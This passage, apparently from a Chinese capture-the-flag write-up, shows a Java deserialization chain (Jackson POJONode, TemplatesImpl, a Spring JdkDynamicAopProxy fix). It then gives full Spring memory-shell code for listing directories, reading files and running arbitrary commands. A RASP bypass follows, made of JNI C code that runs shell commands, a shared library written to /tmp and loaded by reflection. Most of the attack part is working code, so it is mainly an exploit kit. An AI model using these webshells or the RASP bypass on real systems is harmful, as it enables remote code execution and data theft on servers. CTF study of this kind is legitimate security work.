defaultSerializeValue:1142, SerializerProvider (com.fasterxml.jackson.databind)
serialize:115, POJONode (com.fasterxml.jackson.databind.node)
serialize:39, SerializableSerializer (com.fasterxml.jackson.databind.ser.std)
serialize:20, SerializableSerializer (com.fasterxml.jackson.databind.ser.std)
_serialize:480, DefaultSerializerProvider (com.fasterxml.jackson.databind.ser)
serializeValue:319, DefaultSerializerProvider (com.fasterxml.jackson.databind.ser)
serialize:1518, ObjectWriter$Prefetch (com.fasterxml.jackson.databind)
_writeValueAndClose:1219, ObjectWriter (com.fasterxml.jackson.databind)
writeValueAsString:1086, ObjectWriter (com.fasterxml.jackson.databind)
nodeToString:30, InternalNodeMapper (com.fasterxml.jackson.databind.node)
toString:136, BaseJsonNode (com.fasterxml.jackson.databind.node)
```

在 `com.fasterxml.jackson.databind.ser.BeanPropertyWriter#serializeAsField` 方法中利用反射来执行其 `getters` 方法

![微信截图_20231103152329](./images/16.webp)

这次就调用了 getoutputProperties, 很好，👴喜欢🤪

那就往前看看哪里获取了 `getters`

![微信截图_20231103152702](./images/17.webp)

在 `com.fasterxml.jackson.databind.ser.std.BeanSerializerBase#serializeFields` 中， `prop` 数组存储了 `getters` , 通过循环遍历所有 `getters` 并调用 `serializeAsField`

追踪一下这个变量，从  `_props` 获得

最终在 `com.fasterxml.jackson.databind.introspect` 赋值

```java
collectAll:418, POJOPropertiesCollector (com.fasterxml.jackson.databind.introspect)
getJsonValueAccessor:270, POJOPropertiesCollector (com.fasterxml.jackson.databind.introspect)
findJsonValueAccessor:258, BasicBeanDescription (com.fasterxml.jackson.databind.introspect)
findSerializerByAnnotations:391, BasicSerializerFactory (com.fasterxml.jackson.databind.ser)
_createSerializer2:224, BeanSerializerFactory (com.fasterxml.jackson.databind.ser)
createSerializer:173, BeanSerializerFactory (com.fasterxml.jackson.databind.ser)
_createUntypedSerializer:1495, SerializerProvider (com.fasterxml.jackson.databind)
_createAndCacheUntypedSerializer:1443, SerializerProvider (com.fasterxml.jackson.databind)
findValueSerializer:544, SerializerProvider (com.fasterxml.jackson.databind)
findTypedValueSerializer:822, SerializerProvider (com.fasterxml.jackson.databind)
defaultSerializeValue:1142, SerializerProvider (com.fasterxml.jackson.databind)
serialize:115, POJONode (com.fasterxml.jackson.databind.node)
serialize:39, SerializableSerializer (com.fasterxml.jackson.databind.ser.std)
serialize:20, SerializableSerializer (com.fasterxml.jackson.databind.ser.std)
_serialize:480, DefaultSerializerProvider (com.fasterxml.jackson.databind.ser)
serializeValue:319, DefaultSerializerProvider (com.fasterxml.jackson.databind.ser)
serialize:1518, ObjectWriter$Prefetch (com.fasterxml.jackson.databind)
_writeValueAndClose:1219, ObjectWriter (com.fasterxml.jackson.databind)
writeValueAsString:1086, ObjectWriter (com.fasterxml.jackson.databind)
nodeToString:30, InternalNodeMapper (com.fasterxml.jackson.databind.node)
toString:136, BaseJsonNode (com.fasterxml.jackson.databind.node)
```

![微信截图_20231103220943](./images/18.webp)

这里就是第一次决定 `getters` 顺序

![微信截图_20231104081525](./images/19.webp)

随后通过 `getDeclaredMethods` 获取方法，那这里获取方法的顺序是不固定的。

并且，在 `com.fasterxml.jackson.databind.SerializerProvider#findTypedValueSerializer` 方法里，会将获取的方法顺序进行缓存，之前提到过了，缓存后会进入其它 if。

因此第一次打不通，之后也无法打通了

### 为什么顺序不一定

获取顺序是根据地址的大小来排序的，期间存在内存 free 的动作，那地址是不会一直线性变化的，之所以不按照字母排序，主要还是为了速度考虑，根据地址排序是最快的。

是反射 `getDeclaredMethods` 获取到方法的顺序是不确定的，最终导致执行相关 getter 方法的顺序也是不确定的，当 `TemplatesImpl` 的 `getStylesheetDOM` 方法先于 `getOutputProperties` 方法执行时就会导致空指针异常从而导致调用链报错中断，exp 利用失败。

### 解决方法😊

`org.springframework.aop.framework.JdkDynamicAopProxy` 解决问题

#### 实现

众所周知，java 有个 b 玩意叫做 `动态代理` ，很 nb,👴只在 cc 中用过，不清楚.

```java
package org.example;

import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Method;
import java.lang.reflect.Proxy;

public class Test {
    public static void main(String[] args) {

        Object myProxy = Proxy.newProxyInstance(TestProxy.class.getClassLoader(), new Class[]{TestInterface1.class, TestInterface2.class}, new MyHandler());
        for(Method m: myProxy.getClass().getDeclaredMethods()) {
            System.out.println(m.getName());
        }
    }
}

interface TestInterface1 {
    public void say();
}

interface TestInterface2 {
    public void test();
}

class TestProxy {

    public void eat() {
        System.out.println("eat something");
    }
    public void say() {
        System.out.println("say something");
    }
    public String getName(String a) {
        return a;
    }
}

class MyHandler implements InvocationHandler {

    @Override
    public Object invoke(Object proxy, Method method, Object[] args) throws Throwable {
        System.out.println("invoke dynamic proxy handler");
        return null;
    }
}
```

![微信截图_20231105214715](./images/20.webp)

这是执行结果，可以看懂能获取到的方法，完全取决于接口实现了哪些方法

而 `javax.xml.transform.Templates` 接口其只有 `newTransformer` 和 `getOutputProperties` 这个两个方法，让他作为我们代理所需的接口，这样最终通过 `getDeclaredMethods` 获取到的方法就只有 `newTransformer` 和 `getOutputProperties` 了，那么最终获得的 getter 方法便只有 `getOutputProperties` 了。

因此只需要挂代理，就只会获取接口方法

```java
package org.example;

import javax.xml.transform.Templates;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Method;
import java.lang.reflect.Proxy;

public class Test {
    public static void main(String[] args) {

        Object myProxy = Proxy.newProxyInstance(TestProxy.class.getClassLoader(), new Class[]{Templates.class}, new MyHandler());
        for(Method m: myProxy.getClass().getDeclaredMethods()) {
            System.out.println(m.getName());
        }
    }
}

interface TestInterface1 {
    public void say();
}

interface TestInterface2 {
    public void test();
}

class TestProxy {

    public void eat() {
        System.out.println("eat something");
    }
    public void say() {
        System.out.println("say something");
    }
    public String getName(String a) {
        return a;
    }
}

class MyHandler implements InvocationHandler {

    @Override
    public Object invoke(Object proxy, Method method, Object[] args) throws Throwable {
        System.out.println("invoke dynamic proxy handler");
        return null;
    }
}
```

![微信截图_20231106082615](./images/21.webp)

这两个方法是 `Templates` 里面定义的接口方法

`JdkDynamicAopProxy` 是 Spring 框架中的一个类，它实现了 JDK 动态代理机制，用于创建代理对象来实现面向切面编程（AOP）的功能。

![微信截图_20231105215128](./images/22.webp)

这里能够控制 advised

![微信截图_20231105215235](./images/23.webp)

这里会触发反射方法，这里 `advised` 前面说过了可控

我们将所需的 `TemplatesImpl` 的对象用 `org.springframework.aop.framework.AdvisedSupport` 封装即可

```java
Object oldProxy = null;
        boolean setProxyContext = false;
        TargetSource targetSource = this.advised.targetSource;
        Object target = null;
```

![微信截图_20231105215851](./images/24.webp)

![微信截图_20231105220106](./images/25.webp)

### 构造

```java
Class<?> clazz = Class.forName("org.springframework.aop.framework.JdkDynamicAopProxy");
Constructor<?> cons = clazz.getDeclaredConstructor(AdvisedSupport.class);
cons.setAccessible(true);
AdvisedSupport advisedSupport = new AdvisedSupport();
advisedSupport.setTarget(templatesImpl);
InvocationHandler handler = (InvocationHandler) cons.newInstance(advisedSupport);
Object proxyObj = Proxy.newProxyInstance(clazz.getClassLoader(), new Class[]{Templates.class}, handler);
POJONode jsonNodes = new POJONode(proxyObj);
```

👴の最後のエクスプロイト

```java
import com.fasterxml.jackson.databind.node.POJONode;
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import javassist.ClassPool;
import javassist.CtClass;
import javassist.CtConstructor;
import com.fasterxml.jackson.databind.node.BaseJsonNode;
import javax.management.BadAttributeValueExpException;
import java.io.*;
import java.lang.reflect.Field;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.Base64;

public class exp {
    public static void main(String[] args)throws Exception{
//        ClassPool classPool = ClassPool.getDefault();
//        CtClass ctClass = classPool.get(evilref.class.getName());

//        CtClass superClass = classPool.get(AbstractTranslet.class.getName());
//        ctClass.setSuperclass(superClass);
//
//        CtConstructor constructor = new CtConstructor(new CtClass[]{},ctClass);
//
//        constructor.setBody("Runtime.getRuntime().exec(\"calc\");");
//
//        ctClass.addConstructor(constructor);

        //byte[][] codes = new byte[][]{code};
        TemplatesImpl templates = new TemplatesImpl();

        ref(templates, "_bytecodes", new byte[][]{});
        ref(templates, "_name", "shanghe");
        ref(templates, "_tfactory", new TransformerFactoryImpl());

        POJONode jsonNodes = new POJONode(templates);
        BadAttributeValueExpException exp = new BadAttributeValueExpException(null);
        Field val = Class.forName("javax.management.BadAttributeValueExpException").getDeclaredField("val");
        val.setAccessible(true);
        val.set(exp,jsonNodes);

        serialize_func.serialize(exp);
        WriteToFileExample(serialize_func.encryptToBase64("ser.bin"));

    }

    public static void WriteToFileExample(String args) {
        String content = "这是要写入文件的字符串内容";

        try {
            BufferedWriter writer = new BufferedWriter(new FileWriter("output.txt"));
            writer.write(args);
            writer.close();
            System.out.println("字符串已成功写入文件。");
        } catch (IOException e) {
            System.out.println("写入文件时发生错误：" + e.getMessage());
        }
    }
    public  static void ref(Object obj,String field,Object value) throws NoSuchFieldException, IllegalAccessException {

        Field reffield = obj.getClass().getDeclaredField(field);
        reffield.setAccessible(true);
        reffield.set(obj,value);

    }
    public static String serial(Object o) throws IOException, NoSuchFieldException{
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(baos);

        oos.writeObject(o);
        oos.close();
        String base64String = Base64.getEncoder().encodeToString(baos.toByteArray());
        return base64String;
    }
    public static void deserial(String data) throws Exception {
        byte[] base64decodedBytes = Base64.getDecoder().decode(data);
        ByteArrayInputStream bais = new ByteArrayInputStream(base64decodedBytes);
        ObjectInputStream ois = new ObjectInputStream(bais);
        ois.readObject();
        ois.close();
    }
}
```

## 内存🐎的使用🥵👴

捏麻麻滴，太复杂了，还要写个内存马找到 RASP, 还好👴技高一筹.

### 列目录

nm, 跟喝大了一样，整这 b 玩意，艹😡

首先来一个递归列出所有目录文件的

```java
import com.sun.org.apache.xalan.internal.xsltc.DOM;
import com.sun.org.apache.xalan.internal.xsltc.TransletException;
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xml.internal.dtm.DTMAxisIterator;
import com.sun.org.apache.xml.internal.serializer.SerializationHandler;
import org.springframework.http.*;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.RequestMapping;
import org.springframework.web.bind.annotation.RequestParam;
import org.springframework.web.context.WebApplicationContext;
import org.springframework.web.context.request.RequestContextHolder;
import org.springframework.web.servlet.mvc.method.RequestMappingInfo;
import org.springframework.web.servlet.mvc.method.annotation.RequestMappingHandlerMapping;

import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import java.io.File;
import java.io.FileInputStream;
import java.io.IOException;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.util.Base64;

public class exls extends AbstractTranslet {
    @Override
    public void transform(DOM document, SerializationHandler[] handlers) throws TransletException {

    }

    @Override
    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler) throws TransletException {

    }
    static{
        try{

            WebApplicationContext context = (WebApplicationContext) RequestContextHolder.currentRequestAttributes().getAttribute("org.springframework.web.servlet.DispatcherServlet.CONTEXT", 0);

            RequestMappingHandlerMapping mappingHandlerMapping = context.getBean(RequestMappingHandlerMapping.class);
            Field configField = mappingHandlerMapping.getClass().getDeclaredField("config");
            configField.setAccessible(true);
            RequestMappingInfo.BuilderConfiguration config = (RequestMappingInfo.BuilderConfiguration) configField.get(mappingHandlerMapping);
            Method readmethod = exls.class.getMethod("ls", HttpServletRequest.class,HttpServletResponse.class);

            RequestMappingInfo info = RequestMappingInfo.paths("/ls").options(config).build();
            exls readfile_inject = new exls();
            mappingHandlerMapping.registerMapping(info,readfile_inject,readmethod);

        }catch (Exception e){
            e.printStackTrace();
        }

    }

        public static void ls(HttpServletRequest request,HttpServletResponse response) throws IOException {
            String rootDirectory = request.getParameter("dir"); // 替换为你的根目录路径
            listFilesAndDirectories(new File(rootDirectory),response);
            response.getWriter().flush();
        }

        public static void listFilesAndDirectories(File directory,HttpServletResponse response) throws IOException {
            File[] files = directory.listFiles();

            if (files != null) {
                for (File file : files) {
                    if (file.isFile()) {
                        response.getWriter().write("File: " + file.getAbsolutePath());
                    } else if (file.isDirectory()) {
                        response.getWriter().write("Directory: " + file.getAbsolutePath());
                        listFilesAndDirectories(file,response); // 递归遍历子目录
                    }
                }
            }
        }

    }
```

这样的缺点是列出根目录的时候太多杂碎的东西，👴看不动，要不是👴知道 /home 下面有东西，这玩意太难找了.

优化一下

```java
import com.sun.org.apache.xalan.internal.xsltc.DOM;
import com.sun.org.apache.xalan.internal.xsltc.TransletException;
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xml.internal.dtm.DTMAxisIterator;
import com.sun.org.apache.xml.internal.serializer.SerializationHandler;
import org.springframework.http.*;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.RequestMapping;
import org.springframework.web.bind.annotation.RequestParam;
import org.springframework.web.context.WebApplicationContext;
import org.springframework.web.context.request.RequestContextHolder;
import org.springframework.web.servlet.mvc.method.RequestMappingInfo;
import org.springframework.web.servlet.mvc.method.annotation.RequestMappingHandlerMapping;

import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import java.io.File;
import java.io.FileInputStream;
import java.io.IOException;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.util.Base64;

public class exls extends AbstractTranslet {
    @Override
    public void transform(DOM document, SerializationHandler[] handlers) throws TransletException {

    }

    @Override
    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler) throws TransletException {

    }
    static{
        try{

            WebApplicationContext context = (WebApplicationContext) RequestContextHolder.currentRequestAttributes().getAttribute("org.springframework.web.servlet.DispatcherServlet.CONTEXT", 0);

            RequestMappingHandlerMapping mappingHandlerMapping = context.getBean(RequestMappingHandlerMapping.class);
            Field configField = mappingHandlerMapping.getClass().getDeclaredField("config");
            configField.setAccessible(true);
            RequestMappingInfo.BuilderConfiguration config = (RequestMappingInfo.BuilderConfiguration) configField.get(mappingHandlerMapping);
            Method readmethod = exls.class.getMethod("ls1", HttpServletRequest.class,HttpServletResponse.class);

            RequestMappingInfo info = RequestMappingInfo.paths("/ls1").options(config).build();
            exls readfile_inject = new exls();
            mappingHandlerMapping.registerMapping(info,readfile_inject,readmethod);

        }catch (Exception e){
            e.printStackTrace();
        }

    }

        public static void ls1(HttpServletRequest request,HttpServletResponse response) throws IOException {
            String rootDirectory = request.getParameter("dir"); // 替换为你的根目录路径
            listFilesAndDirectories(new File(rootDirectory),response);
            response.getWriter().flush();
        }

        public static void listFilesAndDirectories(File directory,HttpServletResponse response) throws IOException {
            File[] files = directory.listFiles();

            if (files != null) {
                for (File file : files) {
                    if (file!=null) {
                        response.getWriter().write(file.getAbsolutePath()+"\r\n");
                    }
                }
            }
        }

    }
```

![微信截图_20231106112020](./images/26.webp)

这样看起来舒服多了，👴很中意😊

### 读文件

👴想尝试柏璐杯的代码，直接通过 `ResponseEntity` 下载文件，很可惜，失败了，但是涉及到二进制文件的读取，怎么办，👴用 base64 读出来，👴真 tm 是完美天才的 idol (bushi)

终于👴想明白了一件事，写出了内存🐎

```java
import com.sun.org.apache.xalan.internal.xsltc.DOM;
import com.sun.org.apache.xalan.internal.xsltc.TransletException;
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xml.internal.dtm.DTMAxisIterator;
import com.sun.org.apache.xml.internal.serializer.SerializationHandler;
import org.springframework.http.*;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.RequestMapping;
import org.springframework.web.bind.annotation.RequestParam;
import org.springframework.web.context.WebApplicationContext;
import org.springframework.web.context.request.RequestContextHolder;
import org.springframework.web.servlet.mvc.method.RequestMappingInfo;
import org.springframework.web.servlet.mvc.method.annotation.RequestMappingHandlerMapping;

import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import java.io.FileInputStream;
import java.io.IOException;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.util.Base64;

public class exre extends AbstractTranslet {
    @Override
    public void transform(DOM document, SerializationHandler[] handlers) throws TransletException {

    }

    @Override
    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler) throws TransletException {

    }
    static{
        try{

            WebApplicationContext context = (WebApplicationContext) RequestContextHolder.currentRequestAttributes().getAttribute("org.springframework.web.servlet.DispatcherServlet.CONTEXT", 0);

            RequestMappingHandlerMapping mappingHandlerMapping = context.getBean(RequestMappingHandlerMapping.class);
            Field configField = mappingHandlerMapping.getClass().getDeclaredField("config");
            configField.setAccessible(true);
            RequestMappingInfo.BuilderConfiguration config = (RequestMappingInfo.BuilderConfiguration) configField.get(mappingHandlerMapping);
            Method readmethod = exre.class.getMethod("readfile2", HttpServletRequest.class,HttpServletResponse.class);

            RequestMappingInfo info = RequestMappingInfo.paths("/readfile2").options(config).build();
            exre readfile_inject = new exre();
            mappingHandlerMapping.registerMapping(info,readfile_inject,readmethod);

        }catch (Exception e){
            e.printStackTrace();
        }

    }

    public void readfile2(HttpServletRequest request, HttpServletResponse response) throws IOException {

            String filePath = request.getParameter("filepath");
            if(filePath!=null){
                FileInputStream fileInputStream = new FileInputStream(filePath);
                byte[] fileBytes = new byte[fileInputStream.available()];
                fileInputStream.read(fileBytes);
                fileInputStream.close();
                String base64String = Base64.getEncoder().encodeToString(fileBytes);
                response.getWriter().write(base64String);
                response.getWriter().flush();

            }

    }
}
```

什么，你说你不会 base64 转成二进制文件？🤣

自己写个脚本转换都行，👴告诉你，还能上 cyberchef 转换，还能导出为文件😅

## RASP😅😡

绕过 content-length 就简单了？8 可能！

nmb 甚至有 RASP,√Ⅷ,👴没学过.

### 啥事 RASP

在 2012 年的时候，Gartner 引入了 `Runtime application self-protection` 一词，简称为 RASP。它是一种新型应用安全保护技术，它将保护程序像疫苗一样注入到应用程序中，应用程序融为一体，能实时检测和阻断安全攻击，使应用程序具备自我保护能力，当应用程序遭受到实际攻击伤害，就可以自动对其进行防御，而不需要进行人工干预。

RASP 技术可以快速的将安全防御功能整合到正在运行的应用程序中，它拦截从应用程序到系统的所有调用，确保它们是安全的，并直接在应用程序内验证数据请求。Web 和非 Web 应用程序都可以通过 RASP 进行保护。该技术不会影响应用程序的设计，因为 RASP 的检测和保护功能是在应用程序运行的系统上运行的。

👴说人话：就是 nm 把内存过滤，实时动态防护。别人叫内存马，你叫内存盾.

至于这玩意，👴就不在这里赘述了，先等👴新开个文章，记录一下 RASP 的学习笔记.

👴回来了，到了最后的步骤了., 看👴绕过这该死的 RASP.

通过 java-agent 插桩技术，hook 住了一些底层的类，使得 java 的 exec 不能够执行

一般是 unix 或这 forkandexec

`forkAndExec` 通常是与操作系统进程管理相关的操作，用于在类 Unix 操作系统中（如 Linux）创建子进程并在子进程中执行指定的程序。

可恶的 RASP hook 住了这些类

![微信截图_20231106112422](./images/27.webp)

![微信截图_20231106112531](./images/28.webp)

甚至还不让本地 JNI 加载了， `loadLibrary0` 也被 hook 了

## 解决方案😒

底层的 native 方法 `java.lang.ClassLoader.NativeLibrary#load` 并未被 hook，并且反射也是可以正常使用的，所以可以尝试使用反射来调用 `java.lang.ClassLoader.NativeLibrary` 中的 `load` 方法来加载恶意 so 文件执行命令

船新姿势之 `javah`

可以，我就喜欢 h😊

`javah` 是 Java 开发工具包 (JDK) 提供的一个命令行工具，用于生成 Java 类的本地方法接口 (Native Method Interface, JNI) 头文件。JNI 允许 Java 代码与本地（通常是 C 或 C++）代码进行交互，这在某些情况下非常有用，例如与硬件交互或与现有的本地库进行集成。

编写包含本地方法声明的 Java 类，使用 `native` 关键字声明本地方法。

```java
public class EvilClass  {
    public static native String execCmd(String cmd);
}
```

然后使用 javac 编译成 class, 然后使用 javah 编译成 h 文件

```java
javah -jni EvilClass

```

生成的 EvilClass.h 如下

```java
/* DO NOT EDIT THIS FILE - it is machine generated */
#include <jni.h>
/* Header for class EvilClass */

#ifndef _Included_EvilClass
#define _Included_EvilClass
#ifdef __cplusplus
extern "C" {
#endif
/*
 * Class:     EvilClass
 * Method:    execCmd
 * Signature: (Ljava/lang/String;)Ljava/lang/String;
 */
JNIEXPORT jstring JNICALL Java_EvilClass_execCmd
  (JNIEnv *, jclass, jstring);

#ifdef __cplusplus
}
#endif
#endif
```

接下来还要根据这个 h 文件写 C 文件，nm👴不会 c

```c
int execmd(const char *cmd, char *result)
{
    char buffer[1024*12];              //定义缓冲区
    FILE *pipe = popen(cmd, "r"); //打开管道，并执行命令
    if (!pipe)
        return 0; //返回0表示运行失败

    while (!feof(pipe))
    {
        if (fgets(buffer, 128, pipe))
        { //将管道输出到result中
            strcat(result, buffer);
        }
    }
    pclose(pipe); //关闭管道
    return 1;      //返回1表示运行成功
}
```

这里开启了一个缓冲区， `popen` 是 C 中执行命令时打开的一个管道，以只读模式打开。如果为空，则命令执行失败，返回.

同时 while 使用 feof 检测 pipe 状态，未结束就持续从 pipe 里面每次最大获取 128 个字节内容，放到缓冲区，然后将结果追加到 `result` 中.

随后

```c
JNIEXPORT jstring JNICALL Java_EvilClass_execCmd(JNIEnv *env, jclass class_object, jstring jstr)
{
    const char *cstr = (*env)->GetStringUTFChars(env, jstr, NULL); // 获取 Java 字符串 jstr 的 UTF-8 编码
    char result[1024 * 12] = ""; // 定义一个存放命令执行结果的字符数组

    if (1 == execmd(cstr, result)) // 调用之前定义的 execmd 函数来执行系统命令
    {
        // 如果命令执行成功，你可以在这里进行一些处理，但代码中被注释掉了
    }

    char return_messge[100] = ""; // 定义一个存放返回消息的字符数组
    strcat(return_messge, result); // 将命令执行结果追加到返回消息

    jstring cmdresult = (*env)->NewStringUTF(env, return_messge); // 创建一个 Java 字符串，用于存储返回消息

    return cmdresult; // 返回 Java 字符串，包含命令执行结果
}
```

### JNI 规范

**JNI 原型函数：** JNI 规范定义了一组标准的 JNI 函数原型，如 `GetStringUTFChars` 、 `ReleaseStringUTFChars` 等，以方便操作字符串、数组、引用等常见任务。

**JNI 函数命名规范：** JNI 函数的命名必须遵循特定的命名规范，通常是 Java 类名（用下划线替代点号）后跟 Java 方法名。例如，Java 类 `com.example.MyClass` 中的方法 `myNativeFunction` 对应的 JNI 函数应为 `Java_com_example_MyClass_myNativeFunction` 。

**JNIEnv 指针：** JNI 函数的第一个参数是一个 `JNIEnv` 指针，它是一个关于 JNI 环境的上下文。通过 `JNIEnv` ，JNI 函数可以访问 Java 虚拟机的各种功能，如对象创建、方法调用和异常处理。

**数据类型转换：** JNI 定义了各种数据类型的对应关系，以便 Java 和本地代码之间的数据传递。例如，Java 的 `int` 对应 JNI 的 `jint` ，Java 的 `String` 对应 JNI 的 `jstring` 等。JNI 函数允许在这些数据类型之间进行转换。

从参数上看：它接受三个参数： `JNIEnv *env` （JNI 环境指针）、 `jclass class_object` （表示 Java 类的类对象）、 `jstring jstr` （一个 Java 字符串）。

通过 `(*env)->GetStringUTFChars` 函数将 Java 字符串 `jstr` 转换为 C 字符串 `cstr` ，这是因为 `execmd` 函数需要接受 C 字符串作为参数。

中间执行命令，存储.

使用 `(*env)->NewStringUTF` 函数创建一个新的 Java 字符串 `cmdresult` ，用于存储返回消息。

将两部分放在一起，形成 c 文件，然后编译

编译:

```c
gcc -FPIC -I /home/siroha/java8202/include -I /home/siroha/java8202/include/linux -shared -o libcmd.so ./EvilClass.c
base64 -w 0 libcmd.so > Evil.txt
```

写文件的操作

```c
RandomAccessFile randomAccessFile = new RandomAccessFile(LIB_PATH, "rw");
            randomAccessFile.write(jniBytes);
            randomAccessFile.close();
```

最终写个 load 的内存🐎

```c
import com.sun.org.apache.xalan.internal.xsltc.DOM;
import com.sun.org.apache.xalan.internal.xsltc.TransletException;
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xml.internal.dtm.DTMAxisIterator;
import com.sun.org.apache.xml.internal.serializer.SerializationHandler;
import org.springframework.web.context.WebApplicationContext;
import org.springframework.web.context.request.RequestContextHolder;
import org.springframework.web.servlet.mvc.method.RequestMappingInfo;
import org.springframework.web.servlet.mvc.method.annotation.RequestMappingHandlerMapping;

import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import java.io.IOException;
import java.io.RandomAccessFile;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.util.Base64;
import java.util.Vector;

public class EvilClass extends AbstractTranslet {
    public static native String execCmd(String cmd);
    private static final String EVIL_JNI_BASE64 = "";//👴就不放在这里了,太长了,自己生成
    private static final String LIB_PATH = "/tmp/libcmd.so";

    static {

        try{
            byte[] jniBytes = Base64.getDecoder().decode(EVIL_JNI_BASE64);
            RandomAccessFile randomAccessFile = new RandomAccessFile(LIB_PATH, "rw");
            randomAccessFile.write(jniBytes);
            randomAccessFile.close();

            //调用java.lang.ClassLoader$NativeLibrary类的load方法加载动态链接库
            ClassLoader cmdLoader = EvilClass.class.getClassLoader();
            Class<?> classLoaderClazz = Class.forName("java.lang.ClassLoader");
            Class<?> nativeLibraryClazz = Class.forName("java.lang.ClassLoader$NativeLibrary");
            Method load = nativeLibraryClazz.getDeclaredMethod("load", String.class, boolean.class);

            load.setAccessible(true);
            Field field = classLoaderClazz.getDeclaredField("nativeLibraries");
            field.setAccessible(true);

            Vector<Object> libs = (Vector<Object>) field.get(cmdLoader);
            Constructor<?> nativeLibraryCons = nativeLibraryClazz.getDeclaredConstructor(Class.class, String.class, boolean.class);
            nativeLibraryCons.setAccessible(true);
            Object nativeLibraryObj = nativeLibraryCons.newInstance(EvilClass.class, LIB_PATH, false);
            libs.addElement(nativeLibraryObj);
            field.set(cmdLoader, libs);
            load.invoke(nativeLibraryObj, LIB_PATH, false);

            //写入内存马
            WebApplicationContext context = (WebApplicationContext) RequestContextHolder.currentRequestAttributes().getAttribute("org.springframework.web.servlet.DispatcherServlet.CONTEXT", 0);
            RequestMappingHandlerMapping mappingHandlerMapping = context.getBean(RequestMappingHandlerMapping.class);
            Field configField = mappingHandlerMapping.getClass().getDeclaredField("config");
            configField.setAccessible(true);
            RequestMappingInfo.BuilderConfiguration config =
                    (RequestMappingInfo.BuilderConfiguration) configField.get(mappingHandlerMapping);
            Method method2 = EvilClass.class.getMethod("shell", HttpServletRequest.class, HttpServletResponse.class);
            RequestMappingInfo info = RequestMappingInfo.paths("/shell")
                    .options(config)
                    .build();
            EvilClass springControllerMemShell = new EvilClass();
            mappingHandlerMapping.registerMapping(info, springControllerMemShell, method2);

        }catch (Exception e){
            e.printStackTrace();
        }
    }
    public void shell(HttpServletRequest request, HttpServletResponse response) throws IOException {

        String cmd = request.getParameter("cmd");
        if (cmd != null) {
            String execRes = EvilClass.execCmd(cmd);
            response.getWriter().write(execRes);
            response.getWriter().flush();
        }
    }

    @Override
    public void transform(DOM document, SerializationHandler[] handlers) throws TransletException {

    }

    @Override
    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler) throws TransletException {

    }
}
```

`NativeLibrary` 包装到 Vector,Vector 是 `Classloader` 中 `nativeLibraries` 的值，

一般来说用

```c
System.loadLibrary("cmd");
        Command command = new Command();
        String ipconfig = command.exec("ipconfig");
        System.out.println(ipconfig);
```

题目 ban 了.

![微信截图_20231106155628](./images/29.webp)

芜湖，真√Ⅷ 爽，√Ⅷ 真爽，终出了.

捏麻麻地，👴花了几天时间，学了一堆东西.

怎么制作链子，怎么 python 发包，👴在前面已经分析过了。不用问了😅
